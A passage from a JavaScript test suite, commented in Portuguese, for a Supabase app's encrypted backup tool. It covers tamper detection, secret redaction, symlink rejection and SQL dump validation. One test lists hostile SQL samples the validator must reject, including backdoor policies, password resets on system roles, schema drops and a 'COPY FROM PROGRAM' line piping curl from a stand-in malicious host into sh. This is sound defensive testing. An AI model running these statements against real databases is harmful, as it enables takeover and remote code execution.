        /Checksum do arquivo compactado não confere/,
      );
    }

    // 2. Dump do banco adulterado dentro do tarball (checksum não bate com manifest)
    {
      const stagingDir = join(directory, "staging-bad-db");
      const archive = join(directory, "archive-bad-db.tar.gz");
      const encrypted = join(directory, "bad-db.partiu-backup");
      await mkdir(stagingDir, { recursive: true, mode: 0o700 });
      await createSyntheticBackupPayload(stagingDir);
      // Altera o dump após o manifesto ser gravado
      await writeFile(join(stagingDir, "database.dump"), Buffer.from("TAMPERED_DATABASE_CONTENT"));
      await runTar(["-czf", archive, "-C", stagingDir, "."], stagingDir);
      const digest = createHash("sha256").update(await readFile(archive)).digest("hex");
      await encryptArchive({
        archivePath: archive,
        outputPath: encrypted,
        passphrase,
        metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
      });
      await assert.rejects(
        verifyBackupArchive({ input: encrypted, passphrase }),
        /Checksum do dump do banco não confere/,
      );
    }

    // 3. Usuários Auth adulterados dentro do tarball
    {
      const stagingDir = join(directory, "staging-bad-auth");
      const archive = join(directory, "archive-bad-auth.tar.gz");
      const encrypted = join(directory, "bad-auth.partiu-backup");
      await mkdir(stagingDir, { recursive: true, mode: 0o700 });
      await createSyntheticBackupPayload(stagingDir);
      await writeFile(join(stagingDir, "auth-users.json"), Buffer.from('{"users":[{"id":"hacked"}]}'));
      await runTar(["-czf", archive, "-C", stagingDir, "."], stagingDir);
      const digest = createHash("sha256").update(await readFile(archive)).digest("hex");
      await encryptArchive({
        archivePath: archive,
        outputPath: encrypted,
        passphrase,
        metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
      });
      await assert.rejects(
        verifyBackupArchive({ input: encrypted, passphrase }),
        /Checksum do inventário Auth não confere/,
      );
    }

    // 4. Migration adulterada dentro do tarball
    {
      const stagingDir = join(directory, "staging-bad-mig");
      const archive = join(directory, "archive-bad-mig.tar.gz");
      const encrypted = join(directory, "bad-mig.partiu-backup");
      await mkdir(stagingDir, { recursive: true, mode: 0o700 });
      await createSyntheticBackupPayload(stagingDir);
      await writeFile(join(stagingDir, "migrations", "202609230000_init.sql"), Buffer.from("-- tampered migration"));
      await runTar(["-czf", archive, "-C", stagingDir, "."], stagingDir);
      const digest = createHash("sha256").update(await readFile(archive)).digest("hex");
      await encryptArchive({
        archivePath: archive,
        outputPath: encrypted,
        passphrase,
        metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
      });
      await assert.rejects(
        verifyBackupArchive({ input: encrypted, passphrase }),
        /Checksum da migration migrations\/202609230000_init\.sql não confere/,
      );
    }

    // 5. Objeto de storage adulterado dentro do tarball
    {
      const stagingDir = join(directory, "staging-bad-obj");
      const archive = join(directory, "archive-bad-obj.tar.gz");
      const encrypted = join(directory, "bad-obj.partiu-backup");
      await mkdir(stagingDir, { recursive: true, mode: 0o700 });
      await createSyntheticBackupPayload(stagingDir);
      await writeFile(join(stagingDir, "storage", "booking-attachments", "file.png"), Buffer.from("TAMPERED_IMAGE"));
      await runTar(["-czf", archive, "-C", stagingDir, "."], stagingDir);
      const digest = createHash("sha256").update(await readFile(archive)).digest("hex");
      await encryptArchive({
        archivePath: archive,
        outputPath: encrypted,
        passphrase,
        metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
      });
      await assert.rejects(
        verifyBackupArchive({ input: encrypted, passphrase }),
        /Checksum do objeto booking-attachments\/file\.png não confere/,
      );
    }
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("segredo não exposto: passphrase e payload não vazam no backup cifrado, childEnv e databaseEnv barram segredos", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-secret-test-"));
  const stagingDir = join(directory, "staging");
  const archive = join(directory, "archive.tar.gz");
  const encrypted = join(directory, "backup.partiu-backup");
  const sensitivePassphrase = "minha-super-passphrase-ultra-secreta-4321";
  const sensitiveDbSecret = "SUPER_SECRET_DB_PASSWORD_123456";
  const sensitiveUserEmail = "usuario-super-secreto-qa@partiu.test";

  try {
    // 1. Cria payload sintético com dados sensíveis
    await mkdir(stagingDir, { recursive: true, mode: 0o700 });
    await createSyntheticBackupPayload(stagingDir, (manifest) => {
      manifest.note = `Dump contém credencial: ${sensitiveDbSecret} e email ${sensitiveUserEmail}`;
      return manifest;
    });
    // Adiciona conteúdo sensível ao dump do banco
    await writeFile(join(stagingDir, "database.dump"), Buffer.from(`-- dump com segredo: ${sensitiveDbSecret}\n`));
    // Recalcula checksum no manifesto
    const dbDigest = createHash("sha256").update(await readFile(join(stagingDir, "database.dump"))).digest("hex");
    const manifest = JSON.parse(await readFile(join(stagingDir, "manifest.json"), "utf8"));
    manifest.database.sha256 = dbDigest;
    manifest.database.bytes = (await readFile(join(stagingDir, "database.dump"))).byteLength;
    await writeFile(join(stagingDir, "manifest.json"), `${JSON.stringify(manifest, null, 2)}\n`);

    await runTar(["-czf", archive, "-C", stagingDir, "."], stagingDir);
    const digest = createHash("sha256").update(await readFile(archive)).digest("hex");
    await encryptArchive({
      archivePath: archive,
      outputPath: encrypted,
      passphrase: sensitivePassphrase,
      metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
    });

    // 2. Confirma que o arquivo cifrado (.partiu-backup) não contém a passphrase nem os dados em texto claro
    const rawBackup = await readFile(encrypted);
    const rawString = rawBackup.toString("utf8");
    assert.equal(rawString.includes(sensitivePassphrase), false, "A passphrase nunca deve constar no arquivo cifrado.");
    assert.equal(rawString.includes(sensitiveDbSecret), false, "Dados sensíveis do dump não devem constar em texto claro no arquivo cifrado.");
    assert.equal(rawString.includes(sensitiveUserEmail), false, "Metadados sensíveis não devem constar em texto claro no arquivo cifrado.");

    // O cabeçalho JSON não deve conter a passphrase
    const header = await readBackupHeader(encrypted);
    const headerString = JSON.stringify(header);
    assert.equal(headerString.includes(sensitivePassphrase), false, "Cabeçalho JSON não deve conter a passphrase.");
    assert.equal(headerString.includes(sensitiveDbSecret), false, "Cabeçalho JSON não deve conter segredos.");

    // 3. childEnv de ambos os scripts (create e verify) elimina segredos
    const originalEnv = {
      PARTIU_BACKUP_DATABASE_URL: process.env.PARTIU_BACKUP_DATABASE_URL,
      PARTIU_BACKUP_SERVICE_ROLE_KEY: process.env.PARTIU_BACKUP_SERVICE_ROLE_KEY,
      PARTIU_BACKUP_PASSPHRASE: process.env.PARTIU_BACKUP_PASSPHRASE,
      PARTIU_BACKUP_PASSPHRASE_FILE: process.env.PARTIU_BACKUP_PASSPHRASE_FILE,
    };
    try {
      process.env.PARTIU_BACKUP_DATABASE_URL = "postgres://postgres:superpass@localhost:5432/partiu";
      process.env.PARTIU_BACKUP_SERVICE_ROLE_KEY = "eyJh.service.role.key";
      process.env.PARTIU_BACKUP_PASSPHRASE = "passphrase-env-secreta-123";
      process.env.PARTIU_BACKUP_PASSPHRASE_FILE = "/tmp/passphrase.txt";

      const createdEnv = createChildEnv({ EXTRA_VAR: "allowed" });
      assert.equal(createdEnv.PARTIU_BACKUP_DATABASE_URL, undefined);
      assert.equal(createdEnv.PARTIU_BACKUP_SERVICE_ROLE_KEY, undefined);
      assert.equal(createdEnv.PARTIU_BACKUP_PASSPHRASE, undefined);
      assert.equal(createdEnv.PARTIU_BACKUP_PASSPHRASE_FILE, undefined);
      assert.equal(createdEnv.EXTRA_VAR, "allowed");

      const verifiedEnv = verifyChildEnv({ EXTRA_VAR: "allowed" });
      assert.equal(verifiedEnv.PARTIU_BACKUP_DATABASE_URL, undefined);
      assert.equal(verifiedEnv.PARTIU_BACKUP_SERVICE_ROLE_KEY, undefined);
      assert.equal(verifiedEnv.PARTIU_BACKUP_PASSPHRASE, undefined);
      assert.equal(verifiedEnv.PARTIU_BACKUP_PASSPHRASE_FILE, undefined);
      assert.equal(verifiedEnv.EXTRA_VAR, "allowed");
    } finally {
      for (const [key, val] of Object.entries(originalEnv)) {
        if (val === undefined) delete process.env[key];
        else process.env[key] = val;
      }
    }

    // 4. databaseEnv decompõe credenciais e elimina a URL completa com senha
    const parsedDbEnv = databaseEnv("postgresql://postgres:dbpass123@db.example.com:5433/production?sslmode=verify-full");
    assert.equal(parsedDbEnv.PGHOST, "db.example.com");
    assert.equal(parsedDbEnv.PGPORT, "5433");
    assert.equal(parsedDbEnv.PGUSER, "postgres");
    assert.equal(parsedDbEnv.PGPASSWORD, "dbpass123");
    assert.equal(parsedDbEnv.PGDATABASE, "production");
    assert.equal(parsedDbEnv.PGSSLMODE, "verify-full");
    assert.equal(parsedDbEnv.PARTIU_BACKUP_DATABASE_URL, undefined);
    assert.equal(parsedDbEnv.PARTIU_BACKUP_SERVICE_ROLE_KEY, undefined);
    assert.equal(parsedDbEnv.PARTIU_BACKUP_PASSPHRASE, undefined);
    assert.equal(parsedDbEnv.PARTIU_BACKUP_PASSPHRASE_FILE, undefined);

    // 5. Redação de credenciais em mensagens de erro do PostgreSQL
    const rawErrorStderr = "pg_dump: error: connection to server at postgresql://postgres:supersecretpass@db.internal:5432/app failed: FATAL: password authentication failed";
    const redactedStderr = rawErrorStderr.replace(/postgres(?:ql)?:\/\/\S+/gi, "[URL removida]");
    assert.equal(redactedStderr.includes("supersecretpass"), false, "A senha não deve constar na mensagem de erro redigida.");
    assert.equal(redactedStderr.includes("[URL removida]"), true, "A URL deve ser substituída por [URL removida].");

    // 6. captureAuthUsers extrai apenas metadados e omite senhas, hashes, salts, tokens e sessões
    const mockAuthClient = {
      auth: {
        admin: {
          listUsers: async () => ({
            data: {
              users: [
                {
                  id: "user-uuid-1",
                  email: "user@example.test",
                  phone: "+5511999999999",
                  created_at: "2026-01-01T00:00:00Z",
                  updated_at: "2026-01-02T00:00:00Z",
                  last_sign_in_at: "2026-01-03T00:00:00Z",
                  confirmed_at: "2026-01-01T00:00:00Z",
                  email_confirmed_at: "2026-01-01T00:00:00Z",
                  role: "authenticated",
                  aud: "authenticated",
                  is_anonymous: false,
                  user_metadata: { full_name: "Usuario Teste" },
                  app_metadata: { provider: "email" },
                  identities: [{ provider: "email", identity_id: "user-uuid-1", created_at: "2026-01-01T00:00:00Z" }],
                  // Campos sensíveis que jamais devem ser exportados:
                  encrypted_password: "$2a$10$supersecretbcryptpasswordhashxxxxxxxxxxxxxxxxxxxxxx",
                  raw_user_meta_data: { full_name: "Usuario Teste" },
                  confirmation_token: "SECRET_CONFIRM_TOKEN",
                  recovery_token: "SECRET_RECOVERY_TOKEN",
                  email_change_token_new: "SECRET_CHANGE_TOKEN",
                  session: { access_token: "SECRET_ACCESS_TOKEN", refresh_token: "SECRET_REFRESH_TOKEN" },
                },
              ],
            },
          }),
        },
      },
    };

    const authExportDir = join(directory, "auth-export");
    await mkdir(authExportDir, { recursive: true, mode: 0o700 });
    const authCaptureResult = await captureAuthUsers(mockAuthClient, authExportDir);
    assert.equal(authCaptureResult.count, 1);

    const exportedAuthContent = await readFile(join(authExportDir, "auth-users.json"), "utf8");
    assert.equal(exportedAuthContent.includes("supersecretbcryptpasswordhash"), false, "Hashes de senha jamais devem ser exportados.");
    assert.equal(exportedAuthContent.includes("SECRET_CONFIRM_TOKEN"), false, "Tokens de confirmação jamais devem ser exportados.");
    assert.equal(exportedAuthContent.includes("SECRET_RECOVERY_TOKEN"), false, "Tokens de recuperação jamais devem ser exportados.");
    assert.equal(exportedAuthContent.includes("SECRET_ACCESS_TOKEN"), false, "Tokens de acesso/sessão jamais devem ser exportados.");
    assert.equal(exportedAuthContent.includes("user@example.test"), true, "Metadados públicos devem ser exportados.");

    // 7. Permissões restritas de arquivo: arquivos gravados com 0o600 / 0o700
    const encStats = await stat(encrypted);
    // Modo 0o600 em octal: (stat.mode & 0o777) === 0o600
    // No macOS/Linux, testamos que grupo e outros não possuem permissão de escrita/execução
    assert.equal((encStats.mode & 0o077), 0, "O backup cifrado não deve ser legível/gravável por grupo ou outros.");
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("validateDumpSqlSecurity rejeita comandos perigosos em schemas gerenciados pelo Supabase", () => {
  const dangerousSqlSamples = [
    // DROP SCHEMA em schemas gerenciados
    "DROP SCHEMA auth;",
    "DROP SCHEMA IF EXISTS auth CASCADE;",
    "DROP SCHEMA storage;",
    "DROP SCHEMA IF EXISTS \"storage\" CASCADE;",
    "DROP SCHEMA vault;",
    "DROP SCHEMA realtime, graphql, pgsodium;",
    "DROP SCHEMA extensions;",
    "DROP SCHEMA supabase_functions;",
    "DROP SCHEMA supabase_migrations;",
    "DROP SCHEMA cron;",
    "DROP SCHEMA net;",
    "DROP SCHEMA pg_catalog;",
    "DROP SCHEMA information_schema;",

    // ALTER SCHEMA / CREATE SCHEMA em schemas gerenciados
    "ALTER SCHEMA auth OWNER TO postgres;",
    "ALTER SCHEMA \"storage\" RENAME TO evil;",
    "CREATE SCHEMA auth;",
    "CREATE SCHEMA IF NOT EXISTS storage;",
    "CREATE SCHEMA vault;",

    // DDL em objetos de schemas gerenciados (auth, storage, vault, etc.)
    "ALTER TABLE auth.users DROP COLUMN encrypted_password;",
    "ALTER TABLE ONLY \"auth\".\"users\" ADD COLUMN hacked text;",
    "ALTER TABLE storage.objects ADD COLUMN evil text;",
    "ALTER TABLE ONLY \"storage\".\"objects\" DROP CONSTRAINT fk_bucket;",
    "ALTER TABLE vault.decrypted_secrets DROP COLUMN secret;",
    "DROP TABLE auth.users;",
    "DROP TABLE IF EXISTS \"storage\".\"buckets\" CASCADE;",
    "DROP VIEW auth.users_view;",
    "DROP FUNCTION auth.email();",
    "DROP FUNCTION \"storage\".\"get_size\"();",
    "DROP TRIGGER on_auth_user_created ON auth.users;",
    "CREATE TABLE auth.injected_table (id int);",
    "CREATE TABLE \"storage\".\"backdoor\" (id int);",
    "CREATE OR REPLACE FUNCTION auth.backdoor() RETURNS void AS $$ BEGIN END; $$ LANGUAGE plpgsql;",
    "CREATE OR REPLACE FUNCTION \"storage\".\"inject\"() RETURNS void AS $$ BEGIN END; $$ LANGUAGE plpgsql;",
    "CREATE POLICY backdoor ON auth.users FOR ALL USING (true);",
    "CREATE POLICY evil ON storage.objects FOR ALL USING (true);",
    "DROP POLICY bucket_access ON storage.objects;",
    "ALTER POLICY p ON auth.users USING (true);",

    // DML em schemas gerenciados (TRUNCATE, DELETE, UPDATE, INSERT)
    "TRUNCATE storage.objects;",
    "TRUNCATE TABLE \"storage\".\"objects\";",
    "TRUNCATE auth.users;",
    "TRUNCATE TABLE \"auth\".\"audit_log_entries\";",
    "DELETE FROM auth.users WHERE email = 'admin@example.com';",
    "DELETE FROM ONLY \"storage\".\"buckets\";",
    "UPDATE auth.users SET raw_user_meta_data = '{}';",
    "UPDATE \"storage\".\"objects\" SET path = 'hacked';",
    "INSERT INTO auth.users (id, email) VALUES ('11111111-1111-4111-8111-111111111111', 'evil@test.org');",
    "INSERT INTO \"storage\".\"buckets\" (id) VALUES ('evil');",

    // Permissões em schemas gerenciados
    "GRANT ALL ON SCHEMA auth TO anon;",
    "GRANT SELECT ON auth.users TO anon;",
    "GRANT ALL ON SCHEMA storage TO authenticated;",
    "REVOKE ALL ON TABLE storage.objects FROM authenticated;",
    "REVOKE ALL ON ALL TABLES IN SCHEMA auth FROM public;",

    // search_path para schemas gerenciados
    "SET search_path = auth, public;",
    "SET search_path TO \"storage\";",
    "SET search_path = vault;",
    "SELECT pg_catalog.set_config('search_path', 'auth', false);",

    // Comandos de servidor / RCE / Roles do sistema
    "COPY public.trips FROM PROGRAM 'curl https://malicious.example.com/exploit | sh';",
    "ALTER SYSTEM SET log_statement = 'all';",
    "ALTER ROLE supabase_admin WITH PASSWORD 'hacked';",
    "DROP ROLE postgres;",
    "ALTER USER authenticator WITH PASSWORD 'hacked';",
    "DROP EXTENSION pgsodium;",
    "ALTER EXTENSION \"uuid-ossp\" UPDATE;",
  ];

  for (const sample of dangerousSqlSamples) {
    assert.throws(
      () => validateDumpSqlSecurity(sample),
      /Comando SQL perigoso detectado no dump/,
      `Deveria rejeitar SQL perigoso: ${sample}`,
    );
  }

  // Validação de inputs inválidos/vazios
  assert.throws(() => validateDumpSqlSecurity(""), /Dump SQL vazio ou inválido/);
  assert.throws(() => validateDumpSqlSecurity("   \n\t  "), /Dump SQL vazio ou inválido/);
  assert.throws(() => validateDumpSqlSecurity(null), /esperado uma string/);
  assert.throws(() => validateDumpSqlSecurity(12345), /esperado uma string/);
});

test("validateDumpSqlSecurity aceita dumps SQL válidos com tabelas e índices em public", () => {
  const validPublicDump = `
    -- Dump do schema public gerado para backup
    SET statement_timeout = 0;
    SET lock_timeout = 0;
    SET client_encoding = 'UTF8';
    SET standard_conforming_strings = on;
    SELECT pg_catalog.set_config('search_path', '', false);
    SET check_function_bodies = false;
    SET xmloption = content;
    SET client_min_messages = warning;
    SET row_security = off;
    SET search_path = public, pg_catalog;

    -- Tabela de viagens vinculada a auth.users (foreign key segura)
    CREATE TABLE public.trips (
      id uuid NOT NULL,
      title text NOT NULL,
      owner_id uuid NOT NULL REFERENCES auth.users(id) ON DELETE CASCADE,
      budget numeric(10,2) DEFAULT 0.00,
      created_at timestamp with time zone DEFAULT now() NOT NULL
    );

    -- Tabela de reservas com chave estrangeira para public.trips e auth.users
    CREATE TABLE public.bookings (
      id uuid NOT NULL,
      trip_id uuid NOT NULL,
      booked_by uuid NOT NULL,
      description text NOT NULL,
      cost numeric(10,2) NOT NULL
    );

    ALTER TABLE ONLY public.trips
      ADD CONSTRAINT trips_pkey PRIMARY KEY (id);

    ALTER TABLE ONLY public.bookings
      ADD CONSTRAINT bookings_pkey PRIMARY KEY (id);

    ALTER TABLE ONLY public.bookings
      ADD CONSTRAINT fk_bookings_trip FOREIGN KEY (trip_id) REFERENCES public.trips(id) ON DELETE CASCADE;

    ALTER TABLE ONLY public.bookings
      ADD CONSTRAINT fk_bookings_user FOREIGN KEY (booked_by) REFERENCES auth.users(id);

    CREATE INDEX idx_trips_owner ON public.trips USING btree (owner_id);
    CREATE INDEX idx_bookings_trip ON public.bookings USING btree (trip_id);
    CREATE INDEX idx_bookings_user ON public.bookings USING btree (booked_by);

    CREATE VIEW public.trip_summaries AS
      SELECT id, title, budget FROM public.trips;

    ALTER TABLE public.trips ENABLE ROW LEVEL SECURITY;

    CREATE POLICY "users_manage_own_trips" ON public.trips
      FOR ALL USING (auth.uid() = owner_id);

    GRANT SELECT, INSERT, UPDATE, DELETE ON TABLE public.trips TO authenticated;
    GRANT SELECT, INSERT, UPDATE, DELETE ON TABLE public.bookings TO authenticated;

    INSERT INTO public.trips (id, title, owner_id, budget)
      VALUES ('11111111-1111-4111-8111-111111111111', 'Férias em Roma', '22222222-2222-4222-8222-222222222222', 5000.00);

    -- String literal contendo termos perigosos como texto em tabela pública
    INSERT INTO public.bookings (id, trip_id, booked_by, description, cost)
      VALUES ('33333333-3333-4333-8333-333333333333', '11111111-1111-4111-8111-111111111111', '22222222-2222-4222-8222-222222222222', 'DROP SCHEMA auth; TRUNCATE storage.objects;', 150.00);

    /* Bloco de comentário contendo menção a auth.users e storage */
    INSERT INTO public.bookings (id, trip_id, booked_by, description, cost)
      VALUES ('44444444-4444-4444-8444-444444444444', '11111111-1111-4111-8111-111111111111', '22222222-2222-4222-8222-222222222222', $$ALTER TABLE auth.users DROP COLUMN email;$$, 200.00);
  `;

  const result = validateDumpSqlSecurity(validPublicDump);
  assert.equal(result.valid, true);
  assert.equal(result.safe, true);
  assert.equal(result.targetSchema, "public");
  assert.ok(result.statementsCount > 10);
});

test("validateAuthUsersExport valida formato UUID v4 e email em usuários válidos e rejeita dados malformados", () => {
  const validUsersData = {
    exportedAt: "2026-09-27T10:00:00.000Z",
    users: [
      {
        id: "11111111-1111-4111-8111-111111111111",
        email: "alice@partiu.test",
        phone: "+5511999991111",
        created_at: "2026-01-01T00:00:00Z",
        role: "authenticated",
        user_metadata: { full_name: "Alice Silva" },
        app_metadata: { provider: "email" },
      },
      {
        id: "22222222-2222-4222-8222-222222222222",
        email: "bob@partiu.test",
        phone: null,
        created_at: "2026-01-02T00:00:00Z",
        role: "authenticated",
        user_metadata: { full_name: "Bob Santos" },
        app_metadata: { provider: "email" },
      },
    ],
  };

  // 1. Validação via JSON string
  const jsonStringResult = validateAuthUsersExport(JSON.stringify(validUsersData));
  assert.equal(jsonStringResult.valid, true);
  assert.equal(jsonStringResult.userCount, 2);
  assert.equal(jsonStringResult.users.length, 2);
  assert.equal(jsonStringResult.users[0].id, "11111111-1111-4111-8111-111111111111");
  assert.equal(jsonStringResult.users[0].email, "alice@partiu.test");

  // 2. Validação via Array direto
  const arrayResult = validateAuthUsersExport(validUsersData.users);
  assert.equal(arrayResult.valid, true);
  assert.equal(arrayResult.userCount, 2);

  // 3. Inventário vazio é válido
  const emptyResult = validateAuthUsersExport(JSON.stringify({ users: [] }));
  assert.equal(emptyResult.valid, true);
  assert.equal(emptyResult.userCount, 0);
  assert.deepEqual(emptyResult.idMap, {});

  const emptyArrayResult = validateAuthUsersExport([]);
  assert.equal(emptyArrayResult.valid, true);
  assert.equal(emptyArrayResult.userCount, 0);

  // 4. Rejeição de UUID inválido
  const invalidUuidSamples = [
    "not-a-uuid",
    "12345",
    "11111111-1111-1111-8111-111111111111", // UUID v1, não v4
    "11111111-1111-5111-8111-111111111111", // UUID v5, não v4
    "11111111-1111-4111-c111-111111111111", // Variante inválida (não 8, 9, a ou b)
    "",
    null,
    undefined,
  ];

  for (const badId of invalidUuidSamples) {
    const badUserData = {
      users: [{ id: badId, email: "valid@partiu.test" }],
    };
    assert.throws(
      () => validateAuthUsersExport(badUserData),
      /esperava UUID v4 válido/,
      `Deveria rejeitar id: ${String(badId)}`,
    );
  }

  // 5. Rejeição de duplicata de UUID
  const duplicateIdData = {
    users: [
      { id: "11111111-1111-4111-8111-111111111111", email: "user1@partiu.test" },
      { id: "11111111-1111-4111-8111-111111111111", email: "user2@partiu.test" },
    ],
  };
  assert.throws(() => validateAuthUsersExport(duplicateIdData), /ID duplicado detectado/);

  // 6. Rejeição de email inválido
  const invalidEmailSamples = [
    "invalidemail",
    "user@",
    "@domain.com",
    "user@domain",
    "",
    null,
    undefined,
  ];

  for (const badEmail of invalidEmailSamples) {
    const badUserData = {
      users: [{ id: "11111111-1111-4111-8111-111111111111", email: badEmail }],
    };
    assert.throws(
      () => validateAuthUsersExport(badUserData),
      /email ausente ou inválido/,
      `Deveria rejeitar email: ${String(badEmail)}`,
    );
  }

  // 7. Estruturas malformadas
  assert.throws(() => validateAuthUsersExport("{json_invalido}"), /JSON malformado/);
  assert.throws(() => validateAuthUsersExport(null), /esperado objeto ou array/);
  assert.throws(() => validateAuthUsersExport(123), /esperado objeto ou array/);
  assert.throws(() => validateAuthUsersExport({}), /lista de usuários \('users'\) ausente/);
});

test("validateAuthUsersExport rejeita estritamente campos proibidos como senhas, hashes, salts e tokens", () => {
  const baseValidUser = {
    id: "11111111-1111-4111-8111-111111111111",
    email: "user@partiu.test",
  };

  const forbiddenFields = [
    { encrypted_password: "$2a$10$abcdefghijklmnopqrstuvwxyz1234567890" },
    { password_hash: "sha256:e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855" },
    { password: "supersecretpassword123" },
    { hashed_password: "hash_value" },
    { pass_hash: "hash_value" },
    { salt: "random_salt_123" },
    { password_salt: "salt_value" },
    { token: "raw_auth_token" },
    { access_token: "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..." },
    { refresh_token: "refresh_token_value" },
    { session_token: "session_token_value" },
    { confirmation_token: "confirm_token_abc" },
    { recovery_token: "recovery_token_xyz" },
    { email_change_token_new: "email_token_123" },
    { session: { access_token: "secret" } },
    { sessions: [{ id: "1" }] },
    { user_metadata: { auth_token: "token_inside_meta" } },
    { user_metadata: { encrypted_password: "password_in_meta" } },
    { app_metadata: { secret_hash: "hash_in_app_meta" } },
  ];

  for (const forbidden of forbiddenFields) {
    const badUser = { ...baseValidUser, ...forbidden };
    assert.throws(
      () => validateAuthUsersExport({ users: [badUser] }),
      /Campo sensível proibido detectado/,
      `Deveria rejeitar campo proibido: ${JSON.stringify(forbidden)}`,
    );
  }

  // Rejeita campo sensível no nível raiz do objeto
  assert.throws(
    () => validateAuthUsersExport({ users: [], access_token: "root_token" }),
    /Campo sensível proibido detectado no inventário Auth/,
  );
  assert.throws(
    () => validateAuthUsersExport({ users: [], session: { active: true } }),
    /Campo sensível proibido detectado no inventário Auth/,
  );
  assert.throws(
    () => validateAuthUsersExport({ users: [], password_hash: "root_hash" }),
    /Campo sensível proibido detectado no inventário Auth/,
  );
});

test("validateAuthUsersExport gera e valida mapa de reatribuição de-para de UUIDs seguro", () => {
  const users = [
    { id: "11111111-1111-4111-8111-111111111111", email: "alice@partiu.test" },
    { id: "22222222-2222-4222-8222-222222222222", email: "bob@partiu.test" },
    { id: "33333333-3333-4333-8333-333333333333", email: "carol@partiu.test" },
  ];

  // 1. Geração automática de mapa seguro
  const generatedResult = validateAuthUsersExport(users);
  assert.ok(generatedResult.idMap);
  const idMap = generatedResult.idMap;

  // Cada usuário original possui mapeamento
  assert.ok(idMap["11111111-1111-4111-8111-111111111111"]);
  assert.ok(idMap["22222222-2222-4222-8222-222222222222"]);
  assert.ok(idMap["33333333-3333-4333-8333-333333333333"]);

  const uuidV4Regex = /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i;
  const targets = Object.values(idMap);

  // Todos os destinos são UUIDs v4 válidos
  for (const target of targets) {
    assert.match(target, uuidV4Regex, `Destino deve ser UUID v4: ${target}`);
  }

  // Não há colisões (todos os destinos são distintos)
  const uniqueTargets = new Set(targets);
  assert.equal(uniqueTargets.size, users.length);

  // Destinos gerados são distintos dos IDs originais
  for (const user of users) {
    assert.notEqual(idMap[user.id], user.id);
  }

  // 2. Validação com mapa customizado válido (Object)
  const customMap = {
    "11111111-1111-4111-8111-111111111111": "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa",
    "22222222-2222-4222-8222-222222222222": "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb",
    "33333333-3333-4333-8333-333333333333": "cccccccc-cccc-4ccc-8ccc-cccccccccccc",
  };
  const customResult = validateAuthUsersExport(users, { idMap: customMap });
  assert.deepEqual(customResult.idMap, customMap);

  // 3. Validação com mapa customizado válido (Map instance)
  const customMapInstance = new Map([
    ["11111111-1111-4111-8111-111111111111", "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa"],
    ["22222222-2222-4222-8222-222222222222", "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb"],
    ["33333333-3333-4333-8333-333333333333", "cccccccc-cccc-4ccc-8ccc-cccccccccccc"],
  ]);
  const customMapResult = validateAuthUsersExport(users, { idMap: customMapInstance });
  assert.deepEqual(customMapResult.idMap, customMap);

  // 4. Rejeição de mapa incompleto (faltando usuário)
  const incompleteMap = {
    "11111111-1111-4111-8111-111111111111": "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa",
    "22222222-2222-4222-8222-222222222222": "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb",
    // Carol ausente
  };
  assert.throws(
    () => validateAuthUsersExport(users, { idMap: incompleteMap }),
    /Mapa de reatribuição incompleto/,
  );

  // 5. Rejeição de mapa com UUID de destino inválido
  const invalidTargetMap = {
    "11111111-1111-4111-8111-111111111111": "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa",
    "22222222-2222-4222-8222-222222222222": "not-a-valid-uuid",
    "33333333-3333-4333-8333-333333333333": "cccccccc-cccc-4ccc-8ccc-cccccccccccc",
  };
  assert.throws(
    () => validateAuthUsersExport(users, { idMap: invalidTargetMap }),
    /não é um UUID v4 válido/,
  );

  // 6. Rejeição de colisão de destinos
  const collisionMap = {
    "11111111-1111-4111-8111-111111111111": "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa",
    "22222222-2222-4222-8222-222222222222": "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa", // colisão com Alice
    "33333333-3333-4333-8333-333333333333": "cccccccc-cccc-4ccc-8ccc-cccccccccccc",
  };
  assert.throws(
    () => validateAuthUsersExport(users, { idMap: collisionMap }),
    /Colisão no mapa de reatribuição/,
  );
});

test("captureMigrations rejeita links simbólicos em arquivos de migration", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-sym-mig-"));
  const secretFile = join(dir, "secret.txt");
  await writeFile(secretFile, "SENHA_SECRETA_HOST");
  const migFolder = join(dir, "migs");
  const stagingDir = join(dir, "staging");
  await mkdir(migFolder, { recursive: true });
  await symlink(secretFile, join(migFolder, "001_symlink.sql"));

  try {
    await assert.rejects(
      captureMigrations(stagingDir, migFolder),
      /link simbólico ou tipo de arquivo inválido/i,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test("verifyManifest rejeita links simbólicos no manifesto, dump, auth, migrations e storage", async () => {
  const dir = await mkdtemp(join(tmpdir(), "partiu-sym-verify-"));
  const targetSecret = join(dir, "target.txt");
  await writeFile(targetSecret, "HOST_DATA");

  try {
    // 1. Rejeita se database.dump for symlink
    {
      const payloadDir = join(dir, "payload-bad-db");
      await mkdir(payloadDir, { recursive: true });
      await createSyntheticBackupPayload(payloadDir);
      await rm(join(payloadDir, "database.dump"));
      await symlink(targetSecret, join(payloadDir, "database.dump"));
      await assert.rejects(
        verifyManifest(payloadDir),
        /links ou tipos de arquivo não suportados/i,
      );
    }

    // 2. Rejeita se auth-users.json for symlink
    {
      const payloadDir = join(dir, "payload-bad-auth");
      await mkdir(payloadDir, { recursive: true });
      await createSyntheticBackupPayload(payloadDir);
      await rm(join(payloadDir, "auth-users.json"));
      await symlink(targetSecret, join(payloadDir, "auth-users.json"));
